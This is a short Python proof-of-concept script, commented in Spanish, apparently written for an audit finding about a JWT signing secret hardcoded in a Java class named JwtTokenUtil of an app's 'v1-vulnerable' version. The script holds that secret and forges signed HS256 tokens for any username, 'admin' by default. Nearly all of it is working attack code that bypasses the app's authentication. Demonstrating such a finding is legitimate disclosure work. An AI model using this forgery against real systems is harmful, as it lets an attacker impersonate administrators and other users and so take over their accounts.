"""
Prueba de concepto - Hallazgo 2: falsificar un JWT con el secreto que estaba en el código.

Uso:
    python forge_jwt.py            -> token para "admin"
    python forge_jwt.py adrian     -> token para cualquier otro usuario

Solo usa la librería estándar de Python (no hace falta instalar nada).
"""
import base64
import hashlib
import hmac
import json
import sys
import time

# Copiado tal cual de JwtTokenUtil.SECRET en la versión v1-vulnerable (público en GitHub)
SECRET = "5367566B59703373367639792F423F4528482B4D6251655468576D5A71347437"

# JwtTokenUtil hace Decoders.BASE64.decode(SECRET): el texto se trata como Base64, no como hex
KEY = base64.b64decode(SECRET)


def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def forge(username: str) -> str:
    now = int(time.time())
    header = {"alg": "HS256"}
    payload = {"sub": username, "iat": now, "exp": now + 30 * 60}

    signing_input = (
        b64url(json.dumps(header, separators=(",", ":")).encode())
        + "."
        + b64url(json.dumps(payload, separators=(",", ":")).encode())
    )
    signature = hmac.new(KEY, signing_input.encode(), hashlib.sha256).digest()
    return signing_input + "." + b64url(signature)


if __name__ == "__main__":
    user = sys.argv[1] if len(sys.argv) > 1 else "admin"
    print(forge(user))
